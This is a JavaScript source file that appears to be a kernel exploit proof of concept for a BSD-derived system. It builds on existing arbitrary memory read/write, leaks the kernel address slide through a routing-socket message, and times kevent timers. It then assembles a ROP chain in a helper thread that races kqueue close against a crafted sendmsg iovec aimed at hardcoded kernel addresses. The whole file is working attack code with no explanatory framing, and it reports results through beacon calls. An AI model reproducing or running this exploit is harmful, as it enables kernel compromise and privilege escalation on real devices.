// probe389 — helper does the whole sequence (stable context):
//   armC(kqC) -> close(kqC) -> sendmsg(5ms) -> armD(kqD) -> sleep(20ms)
//   -> poll kqD -> park
// It stores armC/close/sendmsg/armD/pollD results in stage slots.
// Main sleeps 100 ms, then poll(maxfilesperproc) and reads the slots.
//
// post129 EINVAL           -> write landed during the 5 ms hold
// pollD > 0, post129 == 0  -> head hook was pending; hold too short
// pollD == 0, post129 == 0 -> burst had no backlog this boot
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socket: 97, socketpair: 135, setsockopt: 105, sendto: 133, sendmsg: 28, write: 4, recvfrom: 29, nanosleep: 240, poll: 209 };
const CLOCK_MONOTONIC = 4;
const K = 900, M = 64, BASE_NS = 100000, CAL_NS = 200000, CAL_OFF_NS = 50000000;
const P392_SOL_SOCKET = 0xffff, P392_SO_SNDBUF = 0x1001, P392_SO_SNDTIMEO = 0x1005, P392_MSG_DONTWAIT = 0x80;
const P392_SCG = 0xffffffff83b5c310n, P392_RET180 = 0xffffffff80d08650n;
const P392_THUNK0 = 0xffffffff80472868n, P392_MAXF0 = 0xffffffff83b60428n;
const P392_BIG = 129, P392_VAL = 128;
let ch = 0, tsArr = 0, chOri = 0, evbuf = 0, tsLong = 0;
let sv = 0, iov = 0, msg = 0, sndbuf = 0, timeo = 0;
let opt = 0, rtmts = 0, sleep100 = 0, sleep20 = 0, parkTs = 0, pbig = 0, clk0 = 0, clk1 = 0;
let hst = 0, hparam = 0, htl = 0, hct = 0, hpt = 0;
let sArm = 0, sSend = 0, sArmD = 0, sPoll = 0, sMark = 0;
let kqA = -1, kqC = -1, kqD = -1, rtmFd = -1, sv0 = -1, sv1 = -1;
let aNs = 1000, calOk = -1, leakOk = 0, P392_SLIDE = 0n, rtmRecv = -2;
let basePoll = -2, post129 = -2, post129e = -1, late129 = -2, late129e = -1;
let helperRet = -2, hSend = -2, hArmD = -2, hPoll = -2, hArm = -2;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillCalib() {
  for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(CAL_OFF_NS + CAL_NS));
  fillkev(ch, K, 0x1000, 0);
  for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
}
function fillBurst() {
  const a = Math.max(1, Math.round(aNs));
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function writeRtmMsg() {
  for (let i = 0; i < 0x400; i++) write8(ch + i, 0);
  write16(ch + 0, 0x1f0);
  write8(ch + 2, 5); write8(ch + 3, 4);
  write32(ch + 12, 0x41); write32(ch + 20, 0x1234);
  write8(ch + 0x98, 0x58); write8(ch + 0x99, 2);
  write32(ch + 0x9c, 0x0100007f);
  write8(ch + 0xf0, 0xff); write8(ch + 0xf1, 28);
}
function buildIov() {
  const thunk = P392_THUNK0 + P392_SLIDE;
  const target = P392_MAXF0 + P392_SLIDE;
  const cancel = ((1n << 64n) - thunk + 1n) & 0xffffffffffffffffn;
  const low = BigInt(ch) & 0xffffn;
  const off = Number((BigInt(P392_VAL) - low) & 0xffffn);
  const pend = ch + off;
  for (let j = 0; j < 7; j++) { write64(iov + j * 16, 0n); write64(iov + j * 16 + 8, 0n); }
  write64(iov + 0 * 16, ch);     write64(iov + 0 * 16 + 8, cancel);
  write64(iov + 5 * 16, pend);   write64(iov + 5 * 16 + 8, thunk);
  write64(iov + 6 * 16, target); write64(iov + 6 * 16 + 8, 0n);
  write64(msg + 0x00, 0n); write32(msg + 0x08, 0);
  write64(msg + 0x10, iov); write64(msg + 0x18, 7n);
  write64(msg + 0x20, 0n); write32(msg + 0x28, 0); write32(msg + 0x2c, 0);
}
function buildBig() {
  for (let i = 0; i < P392_BIG; i++) {
    write32(pbig + i * 8, 0xffffffff);
    write32(pbig + i * 8 + 4, 0);
  }
}
function buildHelper(t) {
  const hH = hst + 0x400;
  const hb = [];
  const B = (x) => hb.push(x);
  B(t.pop_rax); B(t.ret);
  // marker
  B(t.pop_rax); B(0x4142); B(t.pop_rdi); B(sMark); B(t.store_rax);
  // armC
  B(t.pop_rax); B(SYS.kevent);
  B(t.pop_rdi); B(kqC); B(t.pop_rsi); B(ch);
  B(t.pop_rdx); B(K); B(t.pop_rcx); B(0); B(t.pop_r8); B(0); B(t.pop_r9); B(0);
  B(t.syscall_wrapper); B(t.pop_rdi); B(sArm); B(t.store_rax);
  // closeC
  B(t.pop_rax); B(SYS.close); B(t.pop_rdi); B(kqC);
  B(t.syscall_wrapper);
  // sendmsg (5 ms)
  B(t.pop_rax); B(SYS.sendmsg);
  B(t.pop_rdi); B(sv0); B(t.pop_rsi); B(msg); B(t.pop_rdx); B(0);
  B(t.syscall_wrapper); B(t.pop_rdi); B(sSend); B(t.store_rax);
  // armD
  B(t.pop_rax); B(SYS.kevent);
  B(t.pop_rdi); B(kqD); B(t.pop_rsi); B(chOri);
  B(t.pop_rdx); B(M); B(t.pop_rcx); B(0); B(t.pop_r8); B(0); B(t.pop_r9); B(0);
  B(t.syscall_wrapper); B(t.pop_rdi); B(sArmD); B(t.store_rax);
  // sleep 20 ms
  B(t.pop_rax); B(SYS.nanosleep); B(t.pop_rdi); B(sleep20); B(t.pop_rsi); B(0);
  B(t.syscall_wrapper);
  // pollD
  B(t.pop_rax); B(SYS.kevent);
  B(t.pop_rdi); B(kqD); B(t.pop_rsi); B(0); B(t.pop_rdx); B(0);
  B(t.pop_rcx); B(evbuf); B(t.pop_r8); B(M); B(t.pop_r9); B(0);
  B(t.syscall_wrapper); B(t.pop_rdi); B(sPoll); B(t.store_rax);
  // park
  const park = hb.length;
  B(t.pop_rax); B(SYS.nanosleep); B(t.pop_rdi); B(parkTs); B(t.pop_rsi); B(0);
  B(t.syscall_wrapper); B(t.pop_rsp); B(hH + park * 8);
  for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
  write64(hparam + 0x00, t.pop_rax);
  write64(hparam + 0x10, hst);
  write64(hparam + 0x18, 0x400);
  write64(hparam + 0x20, htl);
  write64(hparam + 0x30, hct);
  write64(hparam + 0x38, hpt);
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  chOri = malloc(M * 0x20);
  evbuf = malloc(M * 0x20);
  tsLong = malloc(16);
  sv = malloc(8); iov = malloc(112); msg = malloc(0x30);
  sndbuf = malloc(8); timeo = malloc(16);
  opt = malloc(16); rtmts = malloc(16);
  sleep100 = malloc(16); sleep20 = malloc(16); parkTs = malloc(16);
  pbig = malloc(P392_BIG * 8);
  clk0 = malloc(16); clk1 = malloc(16);
  hst = malloc(0x1800); hparam = malloc(0x68);
  htl = malloc(0x40); hct = malloc(8); hpt = malloc(8);
  sArm = malloc(8); sSend = malloc(8); sArmD = malloc(8); sPoll = malloc(8); sMark = malloc(8);
  write32(sndbuf, 1024);
  write64(timeo, 0n); write64(timeo + 8, 5000000n);
  write32(opt, 5);
  write64(rtmts, 0n); write64(rtmts + 8, 10000000n);
  write64(sleep100, 0n); write64(sleep100 + 8, 100000000n);
  write64(sleep20, 0n); write64(sleep20 + 8, 20000000n);
  write64(parkTs, 100n); write64(parkTs + 8, 0n);
  setTs(tsLong, 99, 0n);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqD' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [17, 3, 0], tag: 'rtm' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, sv], tag: 'socketpair' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    writeRtmMsg();
    const plan = [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P392_SOL_SOCKET, P392_SO_SNDBUF, sndbuf, 4], tag: 'sndbuf' },
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P392_SOL_SOCKET, P392_SO_SNDTIMEO, timeo, 16], tag: 'sndtimeo' }];
    plan.push({ rax: SYS.sendto, address: t.syscall_wrapper, args: [sv0, ch, 0x8000, P392_MSG_DONTWAIT, 0, 0], tag: 'fillbig' });
    plan.push({ rax: SYS.setsockopt, address: t.syscall_wrapper, args: [rtmFd, 0xffff, 0x20, opt, 16], tag: 'rtmsopt' });
    plan.push({ rax: SYS.write, address: t.syscall_wrapper, args: [rtmFd, ch, 0x1f0], tag: 'rtmwrite' });
    plan.push({ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [rtmts, 0], tag: 'rtmsleep' });
    plan.push({ rax: SYS.recvfrom, address: t.syscall_wrapper, args: [rtmFd, ch + 0x400, 0x1000, 0, 0, 0], tag: 'rtmrecv' });
    plan.push({ rax: SYS.close, address: t.syscall_wrapper, args: [rtmFd], tag: 'rtmclose' });
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  if (R === 2) {
    fillCalib(); buildBig();
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P392_BIG, 0], tag: 'basePoll' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) {
    if (!leakOk) return [{ address: t.errno_fn, args: [], tag: 'errno' }];
    write32(sArm, 0xdeadbeef); write32(sSend, 0xdeadbeef); write32(sArmD, 0xdeadbeef); write32(sPoll, 0xdeadbeef); write32(sMark, 0);
    fillBurst(); buildIov(); fillkev(chOri, M, 0x7000, tsLong);
    const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
    const thrNew = lk + 0x1d470;
    buildHelper(t);
    return [
      { address: thrNew, args: [hparam, 0x68], tag: 'helper' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep100, 0], tag: 'sleep' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 4) {
    buildBig();
    return [
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P392_BIG, 0], tag: 'post129' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P392_BIG, 0], tag: 'late129' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  const slot = (a) => { try { return read_uint32(read_memory(a, 4, 's'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqA = num(v[1]); kqC = num(v[2]); kqD = num(v[3]); rtmFd = num(v[4]);
    try { sv0 = read_uint32(read_memory(sv, 4, 's'), 0); sv1 = read_uint32(read_memory(sv + 4, 4, 's'), 0); } catch (x) {}
    return false;
  }
  if (R === 1) {
    rtmRecv = num(v[7]);
    try {
      const a = BigInt.asUintN(64, read64(ch + 0x400 + 0x170));
      const b = BigInt.asUintN(64, read64(ch + 0x400 + 0x180));
      const s1 = a - P392_SCG, s2 = b - P392_RET180;
      const ok = (x) => x >= 0n && x < 0x80000000n;
      if (ok(s1) && s1 === s2) { P392_SLIDE = s1; leakOk = 1; } else leakOk = 0;
      beacon('P392L', `recv=${rtmRecv}|slide=0x${P392_SLIDE.toString(16)}|ok=${leakOk}`);
    } catch (x) { leakOk = 0; beacon('P392L', `recv=${rtmRecv}|fail`); }
    return false;
  }
  if (R === 2) {
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1t = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1t - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / K; calOk = 1; } else calOk = 0;
    } catch (x) { calOk = -1; }
    basePoll = num(v[5]);
    beacon('P392CAL', `a=${aNs.toFixed(2)}ns|ok=${calOk}|basePoll129=${basePoll}`);
    return false;
  }
  if (R === 3) {
    helperRet = num(v[1]);
    return false;
  }
  if (R === 4) {
    post129 = num(v[1]);
    const ep = v[2]; if (ep !== null && ep !== undefined) post129e = errnoAt(ep);
    hArm = slot(sArm); hSend = slot(sSend); hArmD = slot(sArmD); hPoll = slot(sPoll);
    const hMark = slot(sMark);
    beacon('P392P', `post129=${post129}/${post129e}|helper=${helperRet}|arm=${hArm}|send=${hSend}|armD=${hArmD}|pollD=${hPoll}|mark=0x${(hMark>>>0).toString(16)}`);
    return false;
  }
  late129 = num(v[1]);
  const ep = v[2]; if (ep !== null && ep !== undefined) late129e = errnoAt(ep);
  beacon('P392LATE', `late129=${late129}/${late129e}`);
  return false;
}
function poc_finish() {
  beacon('P392', `slide=0x${P392_SLIDE.toString(16)}|leak=${leakOk}|a=${aNs.toFixed(1)}|base=${basePoll}|helper=${helperRet}|arm=${hArm}|send=${hSend}|armD=${hArmD}|pollD=${hPoll}|post129=${post129}/${post129e}|late=${late129}/${late129e}`);
}
